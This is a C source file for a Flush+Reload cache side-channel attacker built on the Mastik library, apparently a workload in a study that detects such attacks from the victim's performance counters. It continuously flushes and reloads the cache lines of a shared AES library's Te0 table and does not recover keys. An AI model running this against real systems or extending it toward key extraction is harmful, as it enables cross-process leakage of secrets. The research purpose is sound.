/* Flush+Reload attacker for the standard-tools collection path.
 *
 * A thin driver around Mastik's Flush+Reload primitive (mastik/fr.h). It maps the
 * victim's shared AES library at the file offset of the Te0 T-table, monitors the
 * table's cache lines, and flushes+reloads them continuously for the session
 * duration. Because the library file is shared, those are the same physical lines
 * the victim reads during encryption, so each flush forces the victim to miss and
 * refetch — raising the victim's cache-misses / LLC-misses, the base paper's
 * rank-1/2 features. This is the cross-core channel, so attacker and victim sit on
 * different physical cores (the shared, inclusive L3 carries the eviction).
 *
 * It does not recover the key; the attack's effect is read from the victim's
 * recorded counters. --offset is the file offset of Te0 (the orchestrator computes
 * it from the library's symbol table); --lines is how many 64-byte lines of the
 * table to hit (Te0 is 1 KiB = 16 lines).
 *
 * Build: make -C workloads standard   (links libmastik)
 */

#define _GNU_SOURCE
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#include <mastik/fr.h>
#include <mastik/util.h>

#define LINE 64

static volatile sig_atomic_t g_stop = 0;
static void on_signal(int s) { (void)s; g_stop = 1; }

static uint64_t now_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
}

int main(int argc, char **argv) {
    const char *lib = NULL;
    uint64_t offset = 0;
    int lines = 16;          /* Te0 is 1 KiB = 16 cache lines */
    int batch = 1000;
    double duration = 60.0;

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--lib") && i + 1 < argc) lib = argv[++i];
        else if (!strcmp(argv[i], "--offset") && i + 1 < argc) offset = strtoull(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--lines") && i + 1 < argc) lines = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--batch") && i + 1 < argc) batch = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--duration") && i + 1 < argc) duration = atof(argv[++i]);
        else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
            printf("usage: %s --lib PATH --offset OFF [--lines N] [--batch N] [--duration S]\n", argv[0]);
            return 0;
        } else { fprintf(stderr, "unknown option: %s\n", argv[i]); return 2; }
    }
    if (!lib) { fprintf(stderr, "fr_mastik: --lib is required\n"); return 2; }
    if (lines < 1) lines = 1;
    if (batch < 1) batch = 1;

    signal(SIGINT, on_signal);
    signal(SIGTERM, on_signal);

    void *base = map_offset(lib, offset);
    if (base == NULL) { fprintf(stderr, "fr_mastik: map_offset(%s, 0x%lx) failed\n", lib, offset); return 1; }

    fr_t fr = fr_prepare();
    if (!fr) { fprintf(stderr, "fr_mastik: fr_prepare failed\n"); return 1; }
    int mon = 0;
    for (int i = 0; i < lines; i++)
        if (fr_monitor(fr, (char *)base + (size_t)i * LINE) == 1) mon++;
    if (mon == 0) { fprintf(stderr, "fr_mastik: no lines monitored\n"); return 1; }

    uint16_t *res = calloc((size_t)batch * mon, sizeof(uint16_t));
    if (!res) { fprintf(stderr, "fr_mastik: out of memory\n"); return 1; }

    const uint64_t t_end = now_ns() + (uint64_t)(duration * 1e9);
    unsigned long long rounds = 0;
    while (!g_stop && now_ns() < t_end) {
        fr_repeatedprobe(fr, batch, res, 0);   /* flush + reload each monitored line */
        rounds++;
    }
    printf("fr_mastik: flush+reload %d lines of Te0 (lib %s off 0x%lx), %llu batches x %d, ~%.1fs\n",
           mon, lib, offset, rounds, batch, duration);
    fr_release(fr);
    return 0;
}
